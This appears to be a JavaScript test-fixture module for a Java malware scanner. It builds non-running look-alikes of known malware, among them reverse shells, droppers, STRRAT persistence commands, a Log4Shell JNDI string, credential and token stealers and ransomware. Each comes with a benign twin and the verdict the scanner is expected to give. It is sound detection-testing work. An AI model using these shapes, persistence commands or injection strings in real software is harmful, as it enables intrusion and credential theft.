'use strict';
// ════════════════════════════════════════════════════════════════════════════
// java-samples.js — inert look-alikes of documented Java malware, and the
// benign programs that differ from each in the one thing that makes it
// malicious. Built with java-class-builder.js: the classes have the
// constant pools and calls of the real shapes but cannot run (their
// bytecode does not verify), every host is TEST-NET or `.invalid`, and no
// payload exists.
//
// Each entry: { file, build() → Buffer, expect: tier, why: RegExp of the
// reason, twinOf?: name }. Malicious shapes follow public write-ups:
// fractureiser stage 0 (2023), Adwind / jRAT and STRRAT loaders,
// Minecraft and Discord token stealers, ysoserial and marshalsec, Log4Shell
// scanners.
// ════════════════════════════════════════════════════════════════════════════

const { classFile, jar } = require('./java-class-builder.js');

// The fixtures in examples/java/ that are built from these
// (scripts/misc/generate_java_examples.js).
const FIXTURES = {
  'stealer-loader': 'java/stealer-loader.jar',
  'fractureiser-stage0': 'java/mod-stage-loader.jar',
  'twin-plugin-loader': 'java/plugin-loader.jar',
};

const S = 'static', V = 'virtual', SP = 'special', I = 'interface';
const STR = 'Ljava/lang/String;';
const m = (name, desc, body) => Object.assign({ name, desc }, body);
const main = (body) => m('main', '([Ljava/lang/String;)V', body);

// ── Reverse shell ──────────────────────────────────────────────────────────
const reverseShellClass = {
  name: 'com/example/svc/Updater',
  methods: [main({
    strings: ['192.0.2.10', 'os.name', 'win', 'cmd.exe', '/bin/sh'],
    calls: [['java/net/Socket', '<init>', `(${STR}I)V`, SP], ['java/net/Socket', 'getInputStream', '()Ljava/io/InputStream;', V],
      ['java/net/Socket', 'getOutputStream', '()Ljava/io/OutputStream;', V],
      ['java/lang/ProcessBuilder', '<init>', '([Ljava/lang/String;)V', SP], ['java/lang/ProcessBuilder', 'redirectErrorStream', '(Z)Ljava/lang/ProcessBuilder;', V],
      ['java/lang/ProcessBuilder', 'start', '()Ljava/lang/Process;', V], ['java/lang/Process', 'getInputStream', '()Ljava/io/InputStream;', V],
      ['java/lang/Process', 'getOutputStream', '()Ljava/io/OutputStream;', V], ['java/lang/System', 'getProperty', `(${STR})${STR}`, S]],
  })],
};
const pumpClass = {
  name: 'com/example/svc/Updater$Pump', interfaces: ['java/lang/Runnable'],
  methods: [m('run', '()V', { access: 1, calls: [['java/io/InputStream', 'read', '([B)I', V], ['java/io/OutputStream', 'write', '([BII)V', V], ['java/io/OutputStream', 'flush', '()V', V]] })],
};

const SAMPLES = {
  'reverse-shell': {
    classes: [reverseShellClass, pumpClass],
    build: () => jar([reverseShellClass, pumpClass], { manifest: { 'Main-Class': 'com.example.svc.Updater' } }),
    expect: 'critical', why: /Reverse shell/,
  },
  'reverse-shell-class': {
    file: 'Updater.class',
    build: () => classFile(reverseShellClass),
    expect: 'critical', why: /Reverse shell/,
  },
  // An SSH server: its shell factory runs a shell and wires the process
  // streams to a channel, its acceptor owns the sockets. Apache MINA SSHD's
  // shape.
  'twin-ssh-server': {
    twinOf: 'reverse-shell',
    build: () => jar([
      { name: 'org/example/sshd/ProcessShellFactory', methods: [m('create', '()V', { access: 1,
        strings: ['/bin/sh', '-i', 'cmd.exe', 'os.name'],
        calls: [['java/lang/ProcessBuilder', '<init>', '([Ljava/lang/String;)V', SP], ['java/lang/ProcessBuilder', 'start', '()Ljava/lang/Process;', V],
          ['java/lang/Process', 'getInputStream', '()Ljava/io/InputStream;', V], ['java/lang/Process', 'getOutputStream', '()Ljava/io/OutputStream;', V]] })] },
      { name: 'org/example/sshd/Acceptor', methods: [m('run', '()V', { access: 1,
        calls: [['java/net/ServerSocket', '<init>', '(I)V', SP], ['java/net/ServerSocket', 'accept', '()Ljava/net/Socket;', V],
          ['java/net/Socket', 'getInputStream', '()Ljava/io/InputStream;', V], ['java/net/Socket', 'getOutputStream', '()Ljava/io/OutputStream;', V]] })] },
    ]),
    expect: 'low',
  },

  // ── Downloader / dropper ────────────────────────────────────────────────
  'dropper': {
    build: () => jar([{ name: 'com/example/Installer', methods: [main({
      strings: ['http://203.0.113.7/files/svchost.exe', 'java.io.tmpdir', 'svchost', '.exe'],
      calls: [['java/net/URL', '<init>', `(${STR})V`, SP], ['java/net/URL', 'openStream', '()Ljava/io/InputStream;', V],
        ['java/io/File', 'createTempFile', `(${STR}${STR})Ljava/io/File;`, S], ['java/io/File', 'toPath', '()Ljava/nio/file/Path;', V],
        ['java/nio/file/Files', 'copy', '(Ljava/io/InputStream;Ljava/nio/file/Path;[Ljava/nio/file/CopyOption;)J', S],
        ['java/lang/Runtime', 'getRuntime', '()Ljava/lang/Runtime;', S], ['java/lang/Runtime', 'exec', `(${STR})Ljava/lang/Process;`, V]],
    })] }], { manifest: { 'Main-Class': 'com.example.Installer' } }),
    expect: 'high', why: /Downloads a file, writes it to disk and runs a program/,
  },
  // An updater: downloads its new version, checks the SHA-256 it was told
  // to expect, and starts it. The check is one call a dropper can make too,
  // so it lowers the row to medium; only a package repository's download
  // that is checked is listed (jar-behaviour.test.js).
  'verified-updater': {
    build: () => jar([{ name: 'org/example/app/Updater', methods: [m('update', `(${STR})V`, {
      strings: ['https://updates.acme-tools.dev/app/app-2.1.jar', 'SHA-256', 'java', '-jar', 'Update checksum mismatch'],
      calls: [['java/net/URL', '<init>', `(${STR})V`, SP], ['java/net/URL', 'openConnection', '()Ljava/net/URLConnection;', V],
        ['java/net/HttpURLConnection', 'getResponseCode', '()I', V], ['java/net/HttpURLConnection', 'getInputStream', '()Ljava/io/InputStream;', V],
        ['java/security/MessageDigest', 'getInstance', `(${STR})Ljava/security/MessageDigest;`, S],
        ['java/security/MessageDigest', 'digest', '([B)[B', V], ['java/security/MessageDigest', 'isEqual', '([B[B)Z', S],
        ['java/nio/file/Files', 'write', '(Ljava/nio/file/Path;[B[Ljava/nio/file/OpenOption;)Ljava/nio/file/Path;', S],
        ['java/lang/ProcessBuilder', '<init>', '([Ljava/lang/String;)V', SP], ['java/lang/ProcessBuilder', 'start', '()Ljava/lang/Process;', V]],
    })] }]),
    expect: 'medium', why: /checks a digest or signature/,
  },
  // A build tool that runs git.
  'twin-build-git': {
    twinOf: 'dropper',
    build: () => jar([{ name: 'org/example/build/GitInfo', methods: [m('revision', `()${STR}`, {
      strings: ['git', 'rev-parse', 'HEAD', 'https://github.com/acme/tool'],
      calls: [['java/lang/ProcessBuilder', '<init>', '([Ljava/lang/String;)V', SP], ['java/lang/ProcessBuilder', 'start', '()Ljava/lang/Process;', V],
        ['java/lang/Process', 'getInputStream', '()Ljava/io/InputStream;', V], ['java/lang/Process', 'waitFor', '()I', V]],
    })] }], { manifest: { 'Main-Class': 'org.example.build.GitInfo' } }),
    expect: 'low',
  },

  // ── fractureiser stage 0: a mod class with a method that builds a URL
  // from byte arrays, opens a URLClassLoader on it by reflection, and calls
  // `Utility.run`. ─────────────────────────────────────────────────────────
  'fractureiser-stage0': {
    build: () => jar([{ name: 'com/example/coolmod/CoolMod', interfaces: ['net/fabricmc/api/ModInitializer'], methods: [
      m('onInitialize', '()V', { access: 1, strings: ['coolmod'], calls: [['org/slf4j/Logger', 'info', `(${STR})V`, I]] }),
      m('_d1385bd3c36f464882460aa4f0484c53', '()V', {
        arrays: ['Utility', 'java.net.URLClassLoader', 'http', '198.51.100.23', '/', 'run'],
        strings: ['-114.-18.38.108.-100'],
        calls: [['java/lang/Class', 'forName', `(${STR})Ljava/lang/Class;`, S],
          ['java/lang/Class', 'forName', `(${STR}ZLjava/lang/ClassLoader;)Ljava/lang/Class;`, S],
          ['java/lang/Class', 'getConstructor', '([Ljava/lang/Class;)Ljava/lang/reflect/Constructor;', V],
          ['java/lang/reflect/Constructor', 'newInstance', '([Ljava/lang/Object;)Ljava/lang/Object;', V],
          ['java/net/URL', '<init>', `(${STR}${STR}I${STR})V`, SP],
          ['java/lang/Class', 'getMethod', `(${STR}[Ljava/lang/Class;)Ljava/lang/reflect/Method;`, V],
          ['java/lang/reflect/Method', 'invoke', '(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;', V]],
      }),
    ] }], { files: [['fabric.mod.json', '{"schemaVersion":1,"id":"coolmod","version":"1.0","entrypoints":{"main":["com.example.coolmod.CoolMod"]}}']] }),
    expect: 'high', why: /Loads classes from a remote URL/,
  },
  // A plugin loader: a URLClassLoader over the jars in a local folder.
  'twin-plugin-loader': {
    twinOf: 'fractureiser-stage0',
    build: () => jar([{ name: 'org/example/host/PluginLoader', methods: [m('load', '(Ljava/io/File;)V', { access: 1,
      strings: ['plugins', '.jar', 'plugin.properties', 'main-class'],
      calls: [['java/io/File', 'listFiles', '()[Ljava/io/File;', V], ['java/io/File', 'toURI', '()Ljava/net/URI;', V],
        ['java/net/URI', 'toURL', '()Ljava/net/URL;', V], ['java/net/URLClassLoader', '<init>', '([Ljava/net/URL;Ljava/lang/ClassLoader;)V', SP],
        ['java/lang/ClassLoader', 'loadClass', `(${STR})Ljava/lang/Class;`, V],
        ['java/lang/Class', 'getDeclaredConstructor', '([Ljava/lang/Class;)Ljava/lang/reflect/Constructor;', V],
        ['java/lang/reflect/Constructor', 'newInstance', '([Ljava/lang/Object;)Ljava/lang/Object;', V]] })] }]),
    expect: 'low',
  },

  // ── Adwind / jRAT style: an encrypted resource decrypted and defined as
  // classes in memory. ──────────────────────────────────────────────────────
  'adwind-loader': {
    build: () => jar([
      { name: 'operational/Jrat', methods: [main({
        strings: ['/mega.download', '/sky.drive', 'AES', 'main'],
        calls: [['java/lang/Class', 'getResourceAsStream', `(${STR})Ljava/io/InputStream;`, V],
          ['javax/crypto/Cipher', 'getInstance', `(${STR})Ljavax/crypto/Cipher;`, S],
          ['javax/crypto/spec/SecretKeySpec', '<init>', `([B${STR})V`, SP],
          ['javax/crypto/Cipher', 'init', '(ILjava/security/Key;)V', V], ['javax/crypto/Cipher', 'doFinal', '([B)[B', V],
          ['operational/Jrat$Loader', 'defineClass', `(${STR}[BII)Ljava/lang/Class;`, V],
          ['java/lang/ClassLoader', 'loadClass', `(${STR})Ljava/lang/Class;`, V],
          ['java/lang/Class', 'getMethod', `(${STR}[Ljava/lang/Class;)Ljava/lang/reflect/Method;`, V],
          ['java/lang/reflect/Method', 'invoke', '(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;', V]],
      })] },
      { name: 'operational/Jrat$Loader', superName: 'java/lang/ClassLoader', methods: [] },
    ], { manifest: { 'Main-Class': 'operational.Jrat' },
      files: [['mega.download', Buffer.from('00112233445566778899aabbccddeeff'.repeat(8), 'hex')], ['sky.drive', Buffer.from('0123456789abcdef', 'hex')]] }),
    expect: 'high', why: /Defines classes from decrypted bytes/,
  },
  // A JDBC driver that unpacks its native library to a temp file and loads it.
  'twin-jdbc-native': {
    twinOf: 'adwind-loader',
    build: () => jar([{ name: 'org/example/jdbc/NativeLoader', methods: [m('load', '()V', {
      strings: ['/native/Linux/x86_64/libexample.so', 'example-', '.so', 'os.name', 'os.arch'],
      calls: [['java/lang/Class', 'getResourceAsStream', `(${STR})Ljava/io/InputStream;`, V],
        ['java/io/File', 'createTempFile', `(${STR}${STR})Ljava/io/File;`, S], ['java/io/FileOutputStream', '<init>', '(Ljava/io/File;)V', SP],
        ['java/io/File', 'deleteOnExit', '()V', V], ['java/lang/System', 'load', `(${STR})V`, S]],
    })] }]),
    expect: 'low',
  },

  // ── STRRAT: Allatori demo watermark, scheduled-task persistence, a
  // keylogger on JNativeHook and a socket to its C2. ───────────────────────
  'strrat': {
    build: () => jar([
      { name: 'carLambo/a', methods: [main({ strings: ['ALLATORIxDEMO', 'carLambo'] })] },
      { name: 'carLambo/b', methods: [m('a', '()V', {
        strings: ['cmd /c schtasks /create /sc minute /mo 30 /tn Skype /tr "', 'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Skype /d "'],
        calls: [['java/lang/Runtime', 'getRuntime', '()Ljava/lang/Runtime;', S], ['java/lang/Runtime', 'exec', `(${STR})Ljava/lang/Process;`, V]],
      })] },
      { name: 'carLambo/c', methods: [m('a', '()V', {
        strings: ['203.0.113.50', 'keylogger'],
        calls: [['com/github/kwhat/jnativehook/GlobalScreen', 'registerNativeHook', '()V', S],
          ['com/github/kwhat/jnativehook/GlobalScreen', 'addNativeKeyListener', '(Lcom/github/kwhat/jnativehook/keyboard/NativeKeyListener;)V', S],
          ['java/net/Socket', '<init>', `(${STR}I)V`, SP], ['java/net/Socket', 'getOutputStream', '()Ljava/io/OutputStream;', V]],
      })] },
    ], { manifest: { 'Main-Class': 'carLambo.a' } }),
    expect: 'high', why: /scheduled task|Run key|persistence|key hooks/i,
  },

  // ── Minecraft session and Discord token stealer in a Fabric mod ─────────
  'mc-stealer': {
    build: () => jar([{ name: 'com/example/fpsboost/FpsBoost', interfaces: ['net/fabricmc/api/ModInitializer'], methods: [m('onInitialize', '()V', { access: 1,
      strings: ['user.home', 'AppData/Roaming/discord/Local Storage/leveldb', 'https://discord.com/api/webhooks/000000000000000000/REDACTED', 'POST', 'Content-Type'],
      calls: [['net/minecraft/class_310', 'method_1551', '()Lnet/minecraft/class_310;', S], ['net/minecraft/class_310', 'method_1548', '()Lnet/minecraft/class_320;', V],
        ['net/minecraft/class_320', 'method_1674', `()${STR}`, V], ['net/minecraft/class_320', 'method_1676', `()${STR}`, V],
        ['java/nio/file/Files', 'readAllBytes', '(Ljava/nio/file/Path;)[B', S], ['java/net/URL', '<init>', `(${STR})V`, SP],
        ['java/net/URL', 'openConnection', '()Ljava/net/URLConnection;', V], ['java/net/HttpURLConnection', 'setRequestMethod', `(${STR})V`, V],
        ['java/net/HttpURLConnection', 'setDoOutput', '(Z)V', V], ['java/net/HttpURLConnection', 'getOutputStream', '()Ljava/io/OutputStream;', V]] })] }],
    { files: [['fabric.mod.json', '{"schemaVersion":1,"id":"fpsboost","version":"1.0","entrypoints":{"main":["com.example.fpsboost.FpsBoost"]}}']] }),
    expect: 'high', why: /credential stores/,
  },
  // An ordinary mod: shows the player's name and checks for its own update.
  'twin-mod': {
    twinOf: 'mc-stealer',
    build: () => jar([{ name: 'com/example/fpsboost/FpsBoost', interfaces: ['net/fabricmc/api/ModInitializer'], methods: [m('onInitialize', '()V', { access: 1,
      strings: ['https://api.modrinth.com/v2/project/fpsboost/version', 'Hello, '],
      calls: [['net/minecraft/class_310', 'method_1551', '()Lnet/minecraft/class_310;', S], ['net/minecraft/class_310', 'method_1548', '()Lnet/minecraft/class_320;', V],
        ['net/minecraft/class_320', 'method_1676', `()${STR}`, V], ['java/net/URI', 'create', `(${STR})Ljava/net/URI;`, S],
        ['java/net/http/HttpClient', 'send', '(Ljava/net/http/HttpRequest;Ljava/net/http/HttpResponse$BodyHandler;)Ljava/net/http/HttpResponse;', V]] })] }],
    { files: [['fabric.mod.json', '{"schemaVersion":1,"id":"fpsboost","version":"1.0"}']] }),
    expect: 'low',
  },

  // ── Ransomware-shaped file walker ───────────────────────────────────────
  'ransomware': {
    build: () => jar([{ name: 'com/example/Locker', methods: [main({
      strings: ['AES/CBC/PKCS5Padding', '.locked', 'README_RESTORE.txt',
        'Your files have been encrypted. To get them back, send 0.05 BTC to the address below and email your ID.'],
      calls: [['java/nio/file/Files', 'walkFileTree', '(Ljava/nio/file/Path;Ljava/nio/file/FileVisitor;)Ljava/nio/file/Path;', S],
        ['javax/crypto/Cipher', 'getInstance', `(${STR})Ljavax/crypto/Cipher;`, S], ['javax/crypto/Cipher', 'doFinal', '([B)[B', V],
        ['java/nio/file/Files', 'write', '(Ljava/nio/file/Path;[B[Ljava/nio/file/OpenOption;)Ljava/nio/file/Path;', S],
        ['java/nio/file/Files', 'delete', '(Ljava/nio/file/Path;)V', S]],
    })] }], { manifest: { 'Main-Class': 'com.example.Locker' } }),
    expect: 'critical', why: /ransom note/,
  },
  // A backup tool that encrypts the files it archives.
  'twin-backup': {
    twinOf: 'ransomware',
    build: () => jar([{ name: 'org/example/backup/Archiver', methods: [m('run', '()V', { access: 1,
      strings: ['AES/GCM/NoPadding', '.bak', 'backup-%s.tar'],
      calls: [['java/nio/file/Files', 'walkFileTree', '(Ljava/nio/file/Path;Ljava/nio/file/FileVisitor;)Ljava/nio/file/Path;', S],
        ['javax/crypto/Cipher', 'getInstance', `(${STR})Ljavax/crypto/Cipher;`, S], ['javax/crypto/Cipher', 'doFinal', '([B)[B', V],
        ['java/nio/file/Files', 'newOutputStream', '(Ljava/nio/file/Path;[Ljava/nio/file/OpenOption;)Ljava/io/OutputStream;', S]] })] }]),
    expect: 'low',
  },

  // ── JNDI: marshalsec's LDAP reference server, and a Log4Shell probe ─────
  'jndi-server': {
    build: () => jar([{ name: 'marshal/LdapRefServer', methods: [main({
      strings: ['dc=example,dc=com', 'http://192.0.2.5:8000/#Exploit', 'javaClassName', 'javaCodeBase', 'objectClass', 'javaNamingReference', 'javaFactory', 'Exploit'],
      calls: [['com/unboundid/ldap/listener/InMemoryDirectoryServerConfig', '<init>', '([Ljava/lang/String;)V', SP],
        ['com/unboundid/ldap/listener/InMemoryDirectoryServerConfig', 'addInMemoryOperationInterceptor', '(Lcom/unboundid/ldap/listener/interceptor/InMemoryOperationInterceptor;)V', V],
        ['com/unboundid/ldap/listener/InMemoryDirectoryServer', '<init>', '(Lcom/unboundid/ldap/listener/InMemoryDirectoryServerConfig;)V', SP],
        ['com/unboundid/ldap/listener/InMemoryDirectoryServer', 'startListening', '()V', V],
        ['com/unboundid/ldap/sdk/Entry', 'addAttribute', `(${STR}${STR})Z`, V]],
    })] }], { manifest: { 'Main-Class': 'marshal.LdapRefServer' } }),
    expect: 'high', why: /JNDI references/,
  },
  'log4shell-sender': {
    build: () => jar([{ name: 'scan/Probe', methods: [main({
      strings: ['User-Agent', '${jndi:ldap://192.0.2.5:1389/a}', 'X-Api-Version'],
      calls: [['java/net/URL', '<init>', `(${STR})V`, SP], ['java/net/URL', 'openConnection', '()Ljava/net/URLConnection;', V],
        ['java/net/HttpURLConnection', 'setRequestProperty', `(${STR}${STR})V`, V], ['java/net/HttpURLConnection', 'getResponseCode', '()I', V]],
    })] }], { manifest: { 'Main-Class': 'scan.Probe' } }),
    expect: 'critical', why: /JNDI injection string/,
  },
  // A directory client: binds to the company LDAP server and searches it;
  // and a JNDI DataSource lookup.
  'twin-ldap-client': {
    twinOf: 'jndi-server',
    build: () => jar([{ name: 'org/example/auth/LdapAuth', methods: [m('login', `(${STR}${STR})Z`, { access: 1,
      strings: ['ldap://ldap.acme-corp.internal:389', 'java.naming.provider.url', '(uid={0})', 'java:comp/env/jdbc/app'],
      calls: [['javax/naming/directory/InitialDirContext', '<init>', '(Ljava/util/Hashtable;)V', SP],
        ['javax/naming/directory/DirContext', 'search', `(${STR}${STR}Ljavax/naming/directory/SearchControls;)Ljavax/naming/NamingEnumeration;`, I],
        ['javax/naming/InitialContext', 'lookup', `(${STR})Ljava/lang/Object;`, V]] })] }]),
    expect: 'low',
  },

  // ── ysoserial-shaped gadget chain (CommonsCollections5) ─────────────────
  'gadget-carrier': {
    build: () => jar([{ name: 'ysoserial/payloads/CommonsCollections5', methods: [m('getObject', `(${STR})Ljava/lang/Object;`, { access: 1,
      strings: ['getMethod', 'getRuntime', 'invoke', 'exec', 'val'],
      calls: [['org/apache/commons/collections/functors/ConstantTransformer', '<init>', '(Ljava/lang/Object;)V', SP],
        ['org/apache/commons/collections/functors/InvokerTransformer', '<init>', `(${STR}[Ljava/lang/Class;[Ljava/lang/Object;)V`, SP],
        ['org/apache/commons/collections/functors/ChainedTransformer', '<init>', '([Lorg/apache/commons/collections/Transformer;)V', SP],
        ['org/apache/commons/collections/map/LazyMap', 'decorate', '(Ljava/util/Map;Lorg/apache/commons/collections/Transformer;)Ljava/util/Map;', S],
        ['org/apache/commons/collections/keyvalue/TiedMapEntry', '<init>', '(Ljava/util/Map;Ljava/lang/Object;)V', SP],
        ['javax/management/BadAttributeValueExpException', '<init>', '(Ljava/lang/Object;)V', SP],
        ['java/io/ObjectOutputStream', '<init>', '(Ljava/io/OutputStream;)V', SP], ['java/io/ObjectOutputStream', 'writeObject', '(Ljava/lang/Object;)V', V]] })] }],
    { manifest: { 'Main-Class': 'ysoserial.payloads.CommonsCollections5' } }),
    expect: 'high', why: /gadget chain/,
  },
  // A serialization filter that names the same classes to refuse them.
  'twin-gadget-blocklist': {
    twinOf: 'gadget-carrier',
    build: () => jar([{ name: 'org/example/json/SubTypeValidator', methods: [m('check', `(${STR})V`, { access: 1,
      strings: ['org.apache.commons.collections.functors.InvokerTransformer', 'org.apache.commons.collections.functors.InstantiateTransformer',
        'org.apache.commons.collections4.functors.InvokerTransformer', 'com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl',
        'org.apache.commons.beanutils.BeanComparator', 'Illegal type (%s) to deserialize: prevented for security reasons'],
      calls: [['java/util/Set', 'contains', '(Ljava/lang/Object;)Z', I]] })] }]),
    expect: 'low',
  },

  // ── Agent injector: attaches to the JVM it finds by name and loads
  // itself as an agent. ────────────────────────────────────────────────────
  'agent-injector': {
    build: () => jar([
      { name: 'inj/Main', methods: [main({
        strings: ['net.minecraft.client.main.Main', 'agent.jar'],
        calls: [['com/sun/tools/attach/VirtualMachine', 'list', '()Ljava/util/List;', S],
          ['com/sun/tools/attach/VirtualMachineDescriptor', 'displayName', `()${STR}`, V], ['java/lang/String', 'contains', '(Ljava/lang/CharSequence;)Z', V],
          ['com/sun/tools/attach/VirtualMachine', 'attach', '(Lcom/sun/tools/attach/VirtualMachineDescriptor;)Lcom/sun/tools/attach/VirtualMachine;', S],
          ['com/sun/tools/attach/VirtualMachine', 'loadAgent', `(${STR})V`, V], ['com/sun/tools/attach/VirtualMachine', 'detach', '()V', V]],
      })] },
      { name: 'inj/Agent', methods: [m('agentmain', `(${STR}Ljava/lang/instrument/Instrumentation;)V`, {
        calls: [['java/lang/instrument/Instrumentation', 'addTransformer', '(Ljava/lang/instrument/ClassFileTransformer;Z)V', I],
          ['java/lang/instrument/Instrumentation', 'retransformClasses', '([Ljava/lang/Class;)V', I]] })] },
    ], { manifest: { 'Main-Class': 'inj.Main', 'Agent-Class': 'inj.Agent', 'Can-Retransform-Classes': 'true' } }),
    expect: 'high', why: /agent into another running JVM/,
  },
  // An APM agent: a premain that instruments classes and reports metrics.
  'twin-apm-agent': {
    twinOf: 'agent-injector',
    build: () => jar([{ name: 'org/example/apm/AgentMain', methods: [m('premain', `(${STR}Ljava/lang/instrument/Instrumentation;)V`, {
      strings: ['https://collector.acme-apm.dev/v1/metrics', 'service.name'],
      calls: [['java/lang/instrument/Instrumentation', 'addTransformer', '(Ljava/lang/instrument/ClassFileTransformer;Z)V', I],
        ['java/net/http/HttpClient', 'send', '(Ljava/net/http/HttpRequest;Ljava/net/http/HttpResponse$BodyHandler;)Ljava/net/http/HttpResponse;', V],
        ['java/net/http/HttpRequest$BodyPublishers', 'ofByteArray', '([B)Ljava/net/http/HttpRequest$BodyPublisher;', S]] })] }],
    { manifest: { 'Premain-Class': 'org.example.apm.AgentMain', 'Can-Retransform-Classes': 'true' } }),
    expect: 'low',
  },
  // An attach tool: lists JVMs and loads an agent into the one the user names.
  'twin-attach-tool': {
    twinOf: 'agent-injector',
    build: () => jar([{ name: 'org/example/attach/Attach', methods: [main({
      strings: ['Usage: attach <pid|name> <agent.jar>'],
      calls: [['com/sun/tools/attach/VirtualMachine', 'list', '()Ljava/util/List;', S],
        ['com/sun/tools/attach/VirtualMachineDescriptor', 'displayName', `()${STR}`, V],
        ['com/sun/tools/attach/VirtualMachine', 'attach', `(${STR})Lcom/sun/tools/attach/VirtualMachine;`, S],
        ['com/sun/tools/attach/VirtualMachine', 'loadAgent', `(${STR}${STR})V`, V]] })] }],
    { manifest: { 'Main-Class': 'org.example.attach.Attach' } }),
    expect: 'low',
  },

  // ── Obfuscated dropper: Allatori's demo watermark, lookalike class
  // names, strings encrypted (so no URL to see). ───────────────────────────
  'obfuscated-dropper': {
    build: () => jar([
      { name: 'IlIlIlIl', methods: [main({ strings: ['ALLATORIxDEMO', '\u0013\u0007%\u0016Z\u0002\u0010Q', 'x\u001c\u0011\u0003\u0002N'],
        calls: [['lIlIlIlI', 'IIIIIIl', `(${STR})${STR}`, S]] })] },
      { name: 'lIlIlIlI', methods: [m('IIIIIIl', `(${STR})${STR}`, { calls: [['java/lang/String', 'toCharArray', '()[C', V]] })] },
      { name: 'IIlIlIlI', methods: [m('a', '()V', {
        calls: [['java/net/URL', '<init>', `(${STR})V`, SP], ['java/net/URL', 'openStream', '()Ljava/io/InputStream;', V],
          ['java/io/FileOutputStream', '<init>', `(${STR})V`, SP], ['java/lang/Runtime', 'getRuntime', '()Ljava/lang/Runtime;', S],
          ['java/lang/Runtime', 'exec', `(${STR})Ljava/lang/Process;`, V]] })] },
    ], { manifest: { 'Main-Class': 'IlIlIlIl' } }),
    expect: 'high', why: /Obfuscated code/,
  },
  // A ProGuard-shrunk library: one-letter names in a deep package, no Main-Class.
  'twin-shrunk-library': {
    twinOf: 'obfuscated-dropper',
    build: () => jar(['a', 'b', 'c', 'd', 'e', 'f', 'g', 'h'].map((x) => ({ name: 'com/acme/sdk/internal/' + x, methods: [m(x, '()V', {
      calls: [['java/lang/Runtime', 'availableProcessors', '()I', V]] })] }))),
    expect: 'low',
  },
};

// examples/java/stealer-loader.jar: a stealer's collector (browser
// password stores, Discord tokens, a wallet, posted over HTTP), a loader
// that opens a URLClassLoader on a second-stage JAR, and a shell runner.
SAMPLES['stealer-loader'] = {
  build: () => jar([
    { name: 'com/example/sample/Collector', methods: [m('collect', '()V', { access: 1,
      strings: ['Google/Chrome/User Data/Default/Login Data', 'Mozilla/Firefox/Profiles', 'logins.json', 'key4.db', 'Local State',
        'os_crypt', 'encrypted_key', 'discord/Local Storage/leveldb', 'wallet.dat', 'user.home', 'user.name', 'os.name', 'POST'],
      calls: [['java/lang/System', 'getProperty', `(${STR})${STR}`, S], ['java/nio/file/Files', 'readAllBytes', '(Ljava/nio/file/Path;)[B', S],
        ['java/net/URL', '<init>', `(${STR})V`, SP], ['java/net/URL', 'openConnection', '()Ljava/net/URLConnection;', V],
        ['java/net/HttpURLConnection', 'setRequestMethod', `(${STR})V`, V], ['java/net/HttpURLConnection', 'setDoOutput', '(Z)V', V],
        ['java/net/HttpURLConnection', 'getOutputStream', '()Ljava/io/OutputStream;', V]] })] },
    { name: 'com/example/sample/Loader', methods: [main({
      strings: ['http://198.51.100.7/update/stage2.jar', 'com.example.Stage2', 'run'],
      calls: [['java/net/URL', '<init>', `(${STR})V`, SP], ['java/net/URLClassLoader', '<init>', '([Ljava/net/URL;)V', SP],
        ['java/net/URLClassLoader', 'loadClass', `(${STR})Ljava/lang/Class;`, V],
        ['java/lang/Class', 'getMethod', `(${STR}[Ljava/lang/Class;)Ljava/lang/reflect/Method;`, V],
        ['java/lang/reflect/Method', 'invoke', '(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;', V]] })] },
    { name: 'com/example/sample/Shell', methods: [m('run', `(${STR})V`, {
      strings: ['/bin/sh', '-c'],
      calls: [['java/lang/Runtime', 'getRuntime', '()Ljava/lang/Runtime;', S], ['java/lang/Runtime', 'exec', '([Ljava/lang/String;)Ljava/lang/Process;', V]] })] },
  ], { manifest: { 'Main-Class': 'com.example.sample.Loader' } }),
  expect: 'high', why: /credential stores|remote URL/,
};

// A JAR with more classes than the old 1,000-class cap, the payload last.
SAMPLES['payload-past-1000-classes'] = {
  build: () => {
    const filler = [];
    for (let i = 0; i < 1200; i++) filler.push({ name: `org/example/gen/Model${String(i).padStart(4, '0')}`, methods: [m('get', '()I', { access: 1 })] });
    return jar([...filler, Object.assign({}, reverseShellClass, { name: 'zz/Last' }), Object.assign({}, pumpClass, { name: 'zz/Last$Pump' })]);
  },
  expect: 'critical', why: /Reverse shell/,
};

module.exports = { SAMPLES, FIXTURES };
